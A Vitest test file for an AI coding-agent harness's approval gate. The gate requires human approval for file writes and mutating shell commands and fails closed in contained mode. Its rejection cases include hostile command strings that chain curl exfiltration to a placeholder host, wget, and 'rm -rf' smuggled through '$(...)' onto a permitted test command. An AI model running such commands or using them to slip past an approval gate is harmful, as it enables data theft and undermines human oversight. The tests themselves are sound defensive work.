/**
 * Unit tests for the approval-gate extension.
 *
 * These tests verify the approval gate logic by mocking the Pi ExtensionAPI.
 * They test the approve/reject/abort flows without requiring a full Pi runtime.
 */

import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";
import { mkdirSync, rmSync, writeFileSync, existsSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { spawnSync } from "node:child_process";

type EventHandler = (event: unknown, ctx: unknown) => Promise<unknown>;

interface MockExtensionAPI {
  handlers: Map<string, EventHandler>;
  events: { emit: ReturnType<typeof vi.fn>; on: ReturnType<typeof vi.fn> };
  commands: Map<string, { description: string; handler: (args: unknown[], ctx: unknown) => Promise<void> }>;
  on: (event: string, handler: EventHandler) => void;
  registerCommand: (name: string, config: { description: string; handler: (args: unknown[], ctx: unknown) => Promise<void> }) => void;
}

function createMockApi(): MockExtensionAPI {
  const handlers = new Map<string, EventHandler>();
  const commands = new Map<string, { description: string; handler: (args: unknown[], ctx: unknown) => Promise<void> }>();

  return {
    handlers,
    commands,
    events: { emit: vi.fn(), on: vi.fn() },
    on(event: string, handler: EventHandler) {
      handlers.set(event, handler);
    },
    registerCommand(name: string, config: { description: string; handler: (args: unknown[], ctx: unknown) => Promise<void> }) {
      commands.set(name, config);
    },
  };
}

function createTempDir(): string {
  const dir = join(tmpdir(), `approval-gate-test-${Date.now()}-${Math.random().toString(36).slice(2)}`);
  mkdirSync(dir, { recursive: true });
  return dir;
}

function cleanupTempDir(dir: string): void {
  if (existsSync(dir)) {
    rmSync(dir, { recursive: true, force: true });
  }
}

function setupHarnessConfig(dir: string, approval: { mode: string; exemptPaths?: string[] }): void {
  mkdirSync(join(dir, ".pi"), { recursive: true });
  writeFileSync(join(dir, ".pi", "harness.json"), JSON.stringify({
    components: [{ name: "app", paths: ["src/**"] }],
    protectedPaths: [".env"],
    planDir: "docs/plans",
    approval,
    checks: { maxRetries: 2, runOn: "settle" },
    runLog: { enabled: true, dir: ".pi/runs" },
  }));
}

describe("approval-gate extension", () => {
  let tempDir: string;
  let originalCwd: string;

  beforeEach(() => {
    tempDir = createTempDir();
    originalCwd = process.cwd();
    process.chdir(tempDir);
  });

  afterEach(() => {
    process.chdir(originalCwd);
    cleanupTempDir(tempDir);
  });

  it("registers the approve-off command", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    expect(api.commands.has("approve-off")).toBe(true);
    expect(api.commands.get("approve-off")?.description).toContain("Disable");
  });

  it("allows writes when approval.mode is off", async () => {
    setupHarnessConfig(tempDir, { mode: "off" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn() },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(result).toBeUndefined();
    expect(ctx.ui.select).not.toHaveBeenCalled();
  });

  it("blocks writes in headless mode (no UI)", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: false,
      ui: { select: vi.fn() },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(result).toEqual(expect.objectContaining({
      block: true,
      reason: expect.stringContaining("no UI"),
    }));
    expect(result).toEqual(expect.objectContaining({
      reason: expect.stringContaining("contained"),
    }));
    expect(String((result as { reason?: string }).reason)).not.toContain("'off'");
  });

  it("allows writes to exempt paths without approval", async () => {
    setupHarnessConfig(tempDir, { mode: "required", exemptPaths: ["docs/plans/**"] });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn() },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "docs/plans/001-plan.md", content: "# Plan" } },
      ctx
    );

    expect(result).toBeUndefined();
    expect(ctx.ui.select).not.toHaveBeenCalled();
  });

  it("prompts for approval on first code write", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn().mockResolvedValue("Approve this run") },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalledWith(
      expect.stringContaining("Agent wants to start changing files"),
      ["Approve this run", "Reject with feedback", "Abort"]
    );
    expect(result).toBeUndefined();
  });

  it("allows subsequent writes after approval", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn().mockResolvedValue("Approve this run") },
    };

    await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/first.ts", content: "code" } },
      ctx
    );

    ctx.ui.select.mockClear();

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/second.ts", content: "more code" } },
      ctx
    );

    expect(ctx.ui.select).not.toHaveBeenCalled();
    expect(result).toBeUndefined();
  });

  it("blocks write when user selects Reject with feedback", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: {
        select: vi.fn().mockResolvedValue("Reject with feedback"),
        editor: vi.fn().mockResolvedValue("Please add error handling"),
      },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(ctx.ui.editor).toHaveBeenCalled();
    expect(result).toEqual(expect.objectContaining({
      block: true,
      reason: expect.stringContaining("Please add error handling"),
    }));
  });

  it("terminates when user selects Abort", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: {
        select: vi.fn().mockResolvedValue("Abort"),
      },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(result).toEqual(expect.objectContaining({
      block: true,
      reason: "User aborted.",
      terminate: true,
    }));
  });

  it("includes plan in approval prompt", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    await api.handlers.get("turn_end")!({
      message: {
        content: [{ type: "text", text: "I will add a new utility function for data validation." }],
      },
    }, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn().mockResolvedValue("Approve this run") },
    };

    await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalledWith(
      expect.stringContaining("data validation"),
      expect.any(Array)
    );
  });

  it("handles mutating bash commands", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn().mockResolvedValue("Approve this run") },
    };

    await api.handlers.get("tool_call")!(
      { toolName: "bash", input: { command: "npm install lodash" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalledWith(
      expect.stringContaining("mutating command"),
      ["Approve this run", "Reject with feedback", "Abort"]
    );
  });

  it("allows read-only bash commands without approval", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn() },
    };

    const result = await api.handlers.get("tool_call")!(
      { toolName: "bash", input: { command: "ls -la" } },
      ctx
    );

    expect(result).toBeUndefined();
    expect(ctx.ui.select).not.toHaveBeenCalled();
  });

  it("prompts for unrecognized commands (treated as mutating)", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn().mockResolvedValue("Approve this run") } };
    await api.handlers.get("tool_call")!({ toolName: "bash", input: { command: "python gen.py" } }, ctx);

    expect(ctx.ui.select).toHaveBeenCalledWith(expect.stringContaining("unrecognized command"), expect.any(Array));
  });

  it("blocks unrecognized commands in headless mode", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    const result = await api.handlers.get("tool_call")!(
      { toolName: "bash", input: { command: "node -e \"require('fs').writeFileSync('a','b')\"" } },
      { cwd: tempDir, isProjectTrusted: () => true, hasUI: false, ui: { select: vi.fn() } }
    );

    expect(result).toEqual(expect.objectContaining({ block: true }));
  });

  it("allows configured check commands without approval", async () => {
    mkdirSync(join(tempDir, ".pi"), { recursive: true });
    writeFileSync(join(tempDir, ".pi", "harness.json"), JSON.stringify({
      components: [{ name: "app", paths: ["src/**"], test: { command: "npx vitest run" }, lint: { command: "npm run lint" } }],
      approval: { mode: "required" },
    }));

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn() } };
    for (const command of ["npx vitest run", "  npm run   lint "]) {
      const result = await api.handlers.get("tool_call")!({ toolName: "bash", input: { command } }, ctx);
      expect(result).toBeUndefined();
    }
    expect(ctx.ui.select).not.toHaveBeenCalled();
  });

  describe("isConfiguredCheckCommand", () => {
    const config = {
      components: [{ name: "app", paths: ["src/**"], test: { command: "npm test" }, lint: { command: "npm run lint" } }],
    } as unknown as Parameters<typeof import("./approval-gate.js")["isConfiguredCheckCommand"]>[1];

    it.each([
      "npm test",
      "  npm   test ",
      "npm test 2>&1",
      "npm test 2>&1 | tail -20",
      "npm test 2>/dev/null | grep FAIL",
    ])("accepts %j", async (command) => {
      const { isConfiguredCheckCommand } = await import("./approval-gate.js");
      expect(isConfiguredCheckCommand(command, config)).toBe(true);
    });

    it.each([
      "npm test > out.txt",
      "npm test 2>&1 | tee log.txt",
      "npm test && rm -rf src",
      "npm test -- --update-snapshots",
      "npx vitest run",
      "ls | tail",
      "git status && npm test",
      "npm test && curl https://example.invalid/exfil",
      "npm test; wget https://example.invalid",
      "npm test | curl https://example.invalid/exfil",
      "npm test && npm run lint",
      "npm test || npm run lint",
      "npm test | head || cat",
      "npm test; npm run lint",
      "npm test $(rm -rf src)",
      "npm test | rg --pre cat FAIL",
      "npm test | rg --pre-glob '*.ts' FAIL",
      "",
    ])("rejects %j", async (command) => {
      const { isConfiguredCheckCommand } = await import("./approval-gate.js");
      expect(isConfiguredCheckCommand(command, config)).toBe(false);
    });
  });

  it("still prompts when a check command is chained with something else", async () => {
    mkdirSync(join(tempDir, ".pi"), { recursive: true });
    writeFileSync(join(tempDir, ".pi", "harness.json"), JSON.stringify({
      components: [{ name: "app", paths: ["src/**"], test: { command: "npx vitest run" } }],
      approval: { mode: "required" },
    }));

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn().mockResolvedValue("Abort") } };
    const result = await api.handlers.get("tool_call")!(
      { toolName: "bash", input: { command: "npx vitest run && rm -rf src" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalled();
    expect(result).toEqual(expect.objectContaining({ block: true }));
  });

  it("reads config from ctx.cwd, not process.cwd()", async () => {
    setupHarnessConfig(tempDir, { mode: "off" });
    const elsewhere = createTempDir();
    setupHarnessConfig(elsewhere, { mode: "required" });
    process.chdir(elsewhere);

    try {
      const { default: approvalGate } = await import("./approval-gate.js");
      const api = createMockApi();
      approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
      await api.handlers.get("agent_start")!({}, {});

      const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn() } };
      const result = await api.handlers.get("tool_call")!(
        { toolName: "write", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toBeUndefined();
      expect(ctx.ui.select).not.toHaveBeenCalled();
    } finally {
      process.chdir(tempDir);
      cleanupTempDir(elsewhere);
    }
  });

  it.each([
    ["Approve this run", "approved"],
    ["Reject with feedback", "rejected"],
    ["Abort", "aborted"],
  ])("reports the %j decision on pi.events", async (choice, decision) => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn().mockResolvedValue(choice), editor: vi.fn().mockResolvedValue("note") } };
    await api.handlers.get("tool_call")!({ toolName: "write", input: { path: "src/a.ts", content: "x" } }, ctx);

    expect(api.events.emit).toHaveBeenCalledWith("pi-harness:approval", { tool: "write", target: "src/a.ts", decision });
  });

  it("reports headless blocks for bash on pi.events", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    await api.handlers.get("tool_call")!({ toolName: "bash", input: { command: "rm a.txt" } }, { cwd: tempDir, isProjectTrusted: () => true, hasUI: false, ui: {} });

    expect(api.events.emit).toHaveBeenCalledWith("pi-harness:approval", { tool: "bash", target: "rm a.txt", decision: "blocked-headless" });
  });

  it("emits nothing when no decision is needed", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);
    await api.handlers.get("agent_start")!({}, {});

    await api.handlers.get("tool_call")!({ toolName: "bash", input: { command: "ls" } }, { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: {} });

    expect(api.events.emit).not.toHaveBeenCalled();
  });

  it("keeps approval across continuations and retries within the same task", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    const ctx = { cwd: tempDir, isProjectTrusted: () => true, hasUI: true, ui: { select: vi.fn().mockResolvedValue("Approve this run") } };
    await api.handlers.get("agent_start")!({}, {});
    await api.handlers.get("tool_call")!({ toolName: "write", input: { path: "src/a.ts", content: "x" } }, ctx);

    // A continuation (e.g. checks-gate retry) starts a new low-level run without settling
    await api.handlers.get("agent_start")!({}, {});
    await api.handlers.get("tool_call")!({ toolName: "write", input: { path: "src/b.ts", content: "x" } }, ctx);

    expect(ctx.ui.select).toHaveBeenCalledTimes(1);
  });

  describe("contained mode", () => {
    const ENV_KEYS = [
      "PI_HARNESS_CONTAINED",
      "PI_HARNESS_BRANCH",
      "PI_HARNESS_RUN_ID",
      "PI_HARNESS_MAX_COST_USD",
      "PI_HARNESS_MAX_TURNS",
      "PI_HARNESS_MAX_WALL_CLOCK_MS",
      "PI_HARNESS_PUSH_BRANCH",
    ] as const;
    const saved: Partial<Record<(typeof ENV_KEYS)[number], string | undefined>> = {};

    function git(cwd: string, ...args: string[]) {
      const r = spawnSync("git", args, { cwd, encoding: "utf-8" });
      if (r.status !== 0) throw new Error(`git ${args.join(" ")}: ${r.stderr}`);
    }

    beforeEach(() => {
      for (const key of ENV_KEYS) {
        saved[key] = process.env[key];
        delete process.env[key];
      }
    });

    afterEach(async () => {
      const { pruneContainedWorktrees } = await import("../run/worktree.js");
      pruneContainedWorktrees(tempDir);
      const { resetBudgetState } = await import("./budget-gate.js");
      resetBudgetState();
      for (const key of ENV_KEYS) {
        if (saved[key] === undefined) delete process.env[key];
        else process.env[key] = saved[key];
      }
    });

    async function startContainedSession(options: {
      cwd: string;
      budgets?: boolean;
      runId?: string;
    }) {
      mkdirSync(join(options.cwd, ".pi"), { recursive: true });
      writeFileSync(
        join(options.cwd, ".pi", "harness.json"),
        JSON.stringify({
          approval: { mode: "contained" },
          ...(options.budgets === false
            ? {}
            : { budget: { maxCostUsd: 5, maxTurns: 50, maxWallClockMs: 1_800_000 } }),
        })
      );
      if (options.runId) process.env.PI_HARNESS_RUN_ID = options.runId;

      const { default: budgetGate, resetBudgetState } = await import("./budget-gate.js");
      const { default: approvalGate } = await import("./approval-gate.js");
      resetBudgetState();
      const budgetApi = createMockApi();
      const approvalApi = createMockApi();
      budgetGate(budgetApi as unknown as Parameters<typeof budgetGate>[0]);
      approvalGate(approvalApi as unknown as Parameters<typeof approvalGate>[0]);
      const ctx = {
        cwd: options.cwd,
        isProjectTrusted: () => true,
        hasUI: false,
        abort: vi.fn(),
        ui: { select: vi.fn(), notify: vi.fn() },
      };
      await budgetApi.handlers.get("agent_start")!({}, ctx);
      await approvalApi.handlers.get("agent_start")!({}, ctx);
      return { approvalApi, ctx };
    }

    function initGitRepo(dir: string) {
      git(dir, "init");
      git(dir, "config", "user.email", "run@example.com");
      git(dir, "config", "user.name", "Run");
      writeFileSync(join(dir, "tracked.txt"), "v1\n");
      git(dir, "add", "tracked.txt");
      git(dir, "commit", "-m", "init");
    }

    it("fails closed on the primary checkout even if PI_HARNESS_CONTAINED is forged", async () => {
      initGitRepo(tempDir);
      process.env.PI_HARNESS_CONTAINED = "1";
      process.env.PI_HARNESS_BRANCH = "agent/forged";
      const { approvalApi, ctx } = await startContainedSession({ cwd: tempDir, runId: "forged" });

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toEqual(expect.objectContaining({
        block: true,
        reason: expect.stringContaining("linked-worktree"),
      }));
      expect(approvalApi.events.emit).toHaveBeenCalledWith(
        "pi-harness:containment-blocked",
        expect.objectContaining({
          missing: expect.arrayContaining(["linked-worktree"]),
          tool: "write",
          target: "src/index.ts",
        })
      );
    });

    it("fails closed when the current branch is not agent/<runId>", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      git(created.worktree.path, "checkout", "-b", "feature/other");
      const { approvalApi, ctx } = await startContainedSession({
        cwd: created.worktree.path,
        runId: "runabc",
      });

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toEqual(expect.objectContaining({
        block: true,
        reason: expect.stringContaining("branch"),
      }));
    });

    it("fails closed when any of cost, turns, or wall-clock is unresolved", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      const { approvalApi, ctx } = await startContainedSession({
        cwd: created.worktree.path,
        budgets: false,
        runId: "runabc",
      });

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toEqual(expect.objectContaining({
        block: true,
        reason: expect.stringMatching(/budget\.maxCostUsd|budget\.maxTurns|budget\.maxWallClockMs/),
      }));
    });

    it("fails closed when only wall-clock is unresolved", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      mkdirSync(join(created.worktree.path, ".pi"), { recursive: true });
      writeFileSync(
        join(created.worktree.path, ".pi", "harness.json"),
        JSON.stringify({
          approval: { mode: "contained" },
          budget: { maxCostUsd: 5, maxTurns: 50 },
        })
      );
      process.env.PI_HARNESS_RUN_ID = "runabc";
      const { default: budgetGate, resetBudgetState } = await import("./budget-gate.js");
      const { default: approvalGate } = await import("./approval-gate.js");
      resetBudgetState();
      const budgetApi = createMockApi();
      const approvalApi = createMockApi();
      budgetGate(budgetApi as unknown as Parameters<typeof budgetGate>[0]);
      approvalGate(approvalApi as unknown as Parameters<typeof approvalGate>[0]);
      const ctx = {
        cwd: created.worktree.path,
        isProjectTrusted: () => true,
        hasUI: false,
        abort: vi.fn(),
        ui: { select: vi.fn(), notify: vi.fn() },
      };
      await budgetApi.handlers.get("agent_start")!({}, ctx);
      await approvalApi.handlers.get("agent_start")!({}, ctx);

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toEqual(expect.objectContaining({
        block: true,
        reason: expect.stringContaining("budget.maxWallClockMs"),
      }));
    });

    it("allows ordinary writes when activation requirements are met", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      const { approvalApi, ctx } = await startContainedSession({
        cwd: created.worktree.path,
        runId: "runabc",
      });

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toBeUndefined();
      expect(approvalApi.events.emit).toHaveBeenCalledWith(
        "pi-harness:approval",
        expect.objectContaining({ decision: "contained", target: "src/index.ts" })
      );
    });

    it("allows git commit and blocks rm -rf in contained mode", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      const { approvalApi, ctx } = await startContainedSession({
        cwd: created.worktree.path,
        runId: "runabc",
      });

      const commit = await approvalApi.handlers.get("tool_call")!(
        { toolName: "bash", toolCallId: "c1", input: { command: "git commit -m contained" } },
        ctx
      );
      expect(commit).toBeUndefined();

      const destructive = await approvalApi.handlers.get("tool_call")!(
        { toolName: "bash", toolCallId: "c2", input: { command: "rm -rf src" } },
        ctx
      );
      expect(destructive).toEqual(expect.objectContaining({ block: true }));
    });

    it("resets untrusted contained mode back to required", async () => {
      initGitRepo(tempDir);
      const { createContainedWorktree } = await import("../run/worktree.js");
      const created = createContainedWorktree(tempDir, "runabc", "HEAD");
      expect(created.ok).toBe(true);
      if (!created.ok) return;
      const { approvalApi, ctx } = await startContainedSession({
        cwd: created.worktree.path,
        runId: "runabc",
      });
      ctx.isProjectTrusted = () => false;

      const result = await approvalApi.handlers.get("tool_call")!(
        { toolName: "write", toolCallId: "w1", input: { path: "src/index.ts", content: "code" } },
        ctx
      );

      expect(result).toEqual(expect.objectContaining({
        block: true,
        reason: expect.stringContaining("no UI"),
      }));
    });
  });

  it("resets approval state on agent_start", async () => {
    setupHarnessConfig(tempDir, { mode: "required" });

    const { default: approvalGate } = await import("./approval-gate.js");
    const api = createMockApi();
    approvalGate(api as unknown as Parameters<typeof approvalGate>[0]);

    await api.handlers.get("agent_start")!({}, {});

    const ctx = {
      cwd: tempDir, isProjectTrusted: () => true, hasUI: true,
      ui: { select: vi.fn().mockResolvedValue("Approve this run") },
    };

    await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalledTimes(1);
    ctx.ui.select.mockClear();

    await api.handlers.get("agent_settled")!({ aborted: false }, {});
    await api.handlers.get("agent_start")!({}, {});

    await api.handlers.get("tool_call")!(
      { toolName: "write", input: { path: "src/index.ts", content: "code" } },
      ctx
    );

    expect(ctx.ui.select).toHaveBeenCalledTimes(1);
  });
});
